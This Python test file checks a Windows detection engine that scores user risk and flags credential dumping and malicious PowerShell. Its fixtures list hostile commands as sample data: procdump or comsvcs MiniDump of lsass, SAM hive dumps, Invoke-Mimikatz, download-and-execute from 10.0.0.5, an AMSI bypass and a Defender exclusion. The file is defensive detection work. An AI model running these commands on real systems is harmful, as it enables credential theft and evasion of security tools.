"""Tests for live rules v2 (no ES, no model). Plain runner: python this_file.py"""
import base64
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
import live_rules as lr  # noqa: E402
from windows_cmdline_signals import PS_REPEAT_CAP, has_attack_signature, ps_volume, strong_signals  # noqa: E402

EVENING_WORKER = lr.make_baseline([{"date": f"2026-12-{d:02d}", "hour": h, "priv_4672": 30, "ps_events": 60}
                                   for d in range(1, 11) for h in (18, 19, 20, 21, 22)])


def model(risk=66.0):
    return {"risk_score": risk, "severity": "medium", "alert": risk >= 57.5, "ml_score": 92.0, "baseline_score": 55.0,
            "raw_anomaly_score": 0.1,
            "reasons": ["isolation_forest_anomaly (score=92.0/100)", "unusual_login_hour_vs_user_baseline (10.04 vs 5.50)"]}


def ev(cmd="", code="4688", channel="Security", **ed):
    return {"process": {"command_line": cmd}, "winlog": {"event_id": code, "channel": channel, "event_data": ed}}


def test_usual_hour_is_quiet_and_unusual_hour_keeps_the_model():
    s = lr.score_live(model(), {"ps_events": 50, "priv_4672": 25}, "ali", 20, EVENING_WORKER)
    assert not s["alert"] and s["risk_score"] == 30.0 and not any("login_hour" in r for r in s["reasons"])
    assert lr.score_live(model(), {}, "ali", 3, EVENING_WORKER)["risk_score"] == 66.0


def test_unknown_user_keeps_the_full_model_risk():
    assert lr.score_live(model(), {}, "new_user", 20, None)["alert"]
    short = lr.make_baseline([{"date": "2026-12-01", "hour": 20, "priv_4672": 0, "ps_events": 0}])
    assert lr.score_live(model(), {}, "new_user", 20, short)["alert"]


def test_every_attack_rule_alerts_in_a_usual_hour():
    for sig in ({"suspicious_ps": 1}, {"failed_4625": 5}, {"recon_kinds": ["whoami", "net_user", "net_group"]},
                *({k: 1} for k in lr.STRONG_REASONS)):
        s = lr.score_live(model(5.0), sig, "ali", 20, EVENING_WORKER)
        assert s["alert"] and s["rule_hit"], sig


def test_volume_rules_use_the_users_own_limit():
    assert lr.score_live(model(5.0), {"priv_4672": 31}, "ali", 20, EVENING_WORKER)["risk_score"] == 15.0
    assert lr.score_live(model(5.0), {"priv_4672": 21}, "x", 20, None)["risk_score"] == 15.0


def test_service_accounts_are_rules_only():
    for n in ("SYSTEM", "PC01$", "EE4619EF-0B06-461E-8D81-CAB824717BB3", "MSSQL$SQLEXPRESS", "DWM-1"):
        assert lr.is_service_identity(n)
        assert not lr.score_live(model(), {}, n, 3, None)["alert"]
        assert lr.score_live(model(), {"suspicious_service": 1}, n, 3, None)["alert"]
    assert not lr.is_service_identity("sentinel_test") and not lr.is_service_identity("IT STOCK")


def test_powershell_text_needs_an_attack_signature():
    enc = base64.b64encode("Get-Process | Out-File a.txt".encode("utf-16-le")).decode()
    assert not has_attack_signature("HostApplication=powershell.exe -NoProfile -EncodedCommand " + enc)
    assert not has_attack_signature("Invoke-Expression $cmd")
    assert has_attack_signature("HostApplication=powershell.exe -noP -sta -w 1 -enc " + enc)
    assert has_attack_signature("iex (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a')")


def test_strong_signals():
    assert strong_signals(ev(r"esentutl.exe  /y /vss C:\windows/system32/config/SAM /d C:\ProgramData\SAM")) == {"credential_dump"}
    assert strong_signals(ev(r"schtasks /create /F /tn X /tr notepad.exe /sc ONSTART /ru system /S WORKSTATION6")) == {"suspicious_task"}
    assert strong_signals(ev(code="4720")) == {"account_created"}
    assert strong_signals(ev(code="7045", channel="System", ImagePath="%COMSPEC% /c powershell -enc x")) == {"suspicious_service"}
    for benign in (r"schtasks /query /fo csv", r"schtasks /create /tn Backup /tr C:\tools\backup.exe /sc daily",
                   r"copy C:\app\config\settings.json D:\backup", r"reg query HKLM\SOFTWARE", "whoami /priv"):
        assert strong_signals(ev(benign)) == set(), benign
    assert strong_signals(ev(code="7045", channel="System", ImagePath=r"C:\Program Files\App\svc.exe")) == set()


DUMPS = (
    r"procdump.exe -accepteula -ma lsass.exe C:\Temp\out.dmp",
    r'"C:\Tools\procdump64.exe" -ma lsass',
    r"procdump lsass.exe",
    r"procdump -ma (Get-Process lsass).Id",
    r"procdump64.exe -ma 624 C:\Temp\lsass.dmp",
    r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\x.bin full",
    r"rundll32 comsvcs.dll MiniDump (Get-Process lsass).Id C:\Temp\lsass.dmp full",
    r"reg save HKLM\SAM C:\Temp\sam.hiv",
    r"esentutl.exe /y /vss C:\windows\system32\config\SAM /d C:\Temp\SAM",
    # a search in the same line does not hide a dump
    r"cmd /c findstr foo a.txt & procdump -ma lsass.exe C:\Temp\o.dmp",
    r'cmd /c "findstr foo a.txt" & procdump -ma lsass.exe "C:\Temp\o.dmp"',
    r'bash -c "grep -q x f; procdump -ma lsass.exe o.dmp"',
    "bash -c \"grep 'a|b' f | head\nprocdump -ma lsass.exe\"",
    r'grep "$(procdump -ma lsass.exe o.dmp)" f',
    r'cmd /c "tasklist | findstr lsass" | procdump -ma lsass "o.dmp"',
    # the dump tool renamed to a search tool
    r"C:\Temp\grep.exe -accepteula -ma lsass.exe C:\Temp\o.dmp",
)
SEARCHES = (
    r'"C:\Program Files\Git\usr\bin\grep.exe" -nE mimikatz|procdump|rubeus|lsass phase-4/src/live_rules.py',
    r'bash.exe -c "eval \'cd /d/x; grep -nE \"mimikatz|procdump|rubeus|lsass\" a.py | head -60\' && pwd"',
    r'grep -rn "procdump -ma lsass.exe" docs',
    r'findstr /s /i "procdump lsass" *.log',
    r'findstr /c:"procdump -ma lsass.exe out.dmp" C:\logs\a.txt',
    r"powershell -Command Select-String -Path a.log -Pattern 'procdump.*lsass|comsvcs.dll, MiniDump'",
    r"rg -n 'lsass.*\.dmp' rules",
    "cat note.md: words such as `procdump` and `lsass` were searched",
    r'NewProcessName : ("procdump.exe" or "procdump64.exe") and CommandLine : ("lsass")',
)


def test_credential_dump_commands_are_caught():
    for cmd in DUMPS:
        assert strong_signals(ev(cmd)) == {"credential_dump"}, cmd


def test_searching_for_dump_words_is_not_a_dump():
    for cmd in SEARCHES:
        assert strong_signals(ev(cmd)) == set(), cmd


def b64(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


PS_ATTACKS = (
    "powershell -c Invoke-Mimikatz -DumpCreds",
    'powershell.exe -Command "Invoke-Mimikatz"',
    "powershell -c \"& 'Invoke-Mimikatz'\"",
    "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/Invoke-Mimikatz.ps1'); Invoke-Mimikatz\"",
    "powershell -enc " + b64("Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\"'"),
    "powershell -enc " + b64("mimikatz.exe"),
    r'powershell -c ".\mimikatz.exe privilege::debug exit"',
    r"powershell -File C:\Temp\mimikatz.ps1",
    'powershell -c "Start-Process mimikatz.exe"',
    'powershell -c "cd C:\\Temp; mimikatz"',
    'powershell -c "x.exe sekurlsa::logonpasswords"',  # tool renamed, its module command is not
    'powershell -c "x.exe lsadump::sam"',
    "powershell -c iwr http://10.0.0.5/mimikatz_trunk.zip -OutFile a.zip",
    "CommandInvocation(Invoke-Mimikatz): \"Invoke-Mimikatz\"",
    "function Invoke-Mimikatz { param($x) }",
    "powershell -c [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
    "powershell -c Add-MpPreference -ExclusionPath C:\\Temp",
    # a search in the same line does not hide an attack
    "powershell -c \"Select-String foo a.txt; Invoke-Mimikatz -DumpCreds\"",
    "powershell -c \"sls foo a.txt | iex; iwr http://10.0.0.5/a\"",
    'cmd /c findstr foo a.txt & powershell -c "Invoke-Mimikatz -DumpCreds"',
)
PS_TEXT = (
    r'bash.exe -c "eval \'grep -rnE \"mimikatz|NewProcessName\" src/*.py | head -12\'; powershell -File verify.ps1"',
    "powershell -Command Select-String -Path a.log -Pattern 'Invoke-Mimikatz|sekurlsa::|AmsiUtils'",
    "powershell -c \"Get-Content a.log | sls 'mimikatz.exe'\"",
    "powershell -enc " + b64("Select-String -Path C:\\logs\\*.txt -Pattern 'sekurlsa::logonpasswords'"),
    'powershell findstr /s /i "mimikatz downloadstring iex " *.log',
    'powershell -c "Get-ChildItem | Where-Object { $_.Name -match \'procdump|mimikatz|rubeus\' }"',
    'bash -c "cat > rule.json: CommandLine : (\\"mimikatz\\" or \\"invoke-mimikatz\\") and NewProcessName : \\"powershell.exe\\""',
    r'powershell -c "Set-Content rule.txt \'NewProcessName : *\mimikatz.exe\'"',
    'powershell -c "Add-Content note.md \'the word mimikatz is only mentioned here\'"',
)


def test_powershell_attacks_are_caught():
    for cmd in PS_ATTACKS:
        assert has_attack_signature(cmd), cmd


def test_naming_an_attack_tool_is_not_an_attack():
    for cmd in PS_TEXT:
        assert not has_attack_signature(cmd), cmd


def host_msg(cmd):
    return f"Engine state is changed.\n\tHostApplication={cmd}\n\tEngineVersion=5.1\n\tRunspaceId=x"


def test_ps_volume_counts_an_identical_command_once_per_cap():
    assert ps_volume([host_msg("powershell -c (Get-Process curl).Count")] * 1368) == PS_REPEAT_CAP
    assert ps_volume([host_msg(f"powershell -c Get-Item f{i}") for i in range(600)]) == 600
    assert ps_volume(["no host command"] * 50) == 50


def test_polling_is_quiet_but_varied_activity_and_attacks_still_alert():
    base = lr.make_baseline([{"date": f"2026-12-{d:02d}", "hour": h, "priv_4672": 0, "ps_events": 500, "ps_volume": 200}
                             for d in range(1, 11) for h in (18, 19, 20, 21, 22)])
    assert not lr.score_live(model(), {"ps_events": 1368, "ps_volume": 72}, "ali", 20, base)["alert"]
    assert lr.score_live(model(), {"ps_events": 600, "ps_volume": 600}, "ali", 20, base)["alert"]
    assert lr.score_live(model(5.0), {"ps_events": 1368, "ps_volume": 72, "suspicious_ps": 1}, "ali", 20, base)["alert"]
    # an older baseline without the new measure is compared with the raw count
    assert lr.score_live(model(), {"ps_events": 61, "ps_volume": 8}, "ali", 20, EVENING_WORKER)["alert"]


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            print("PASS", name)
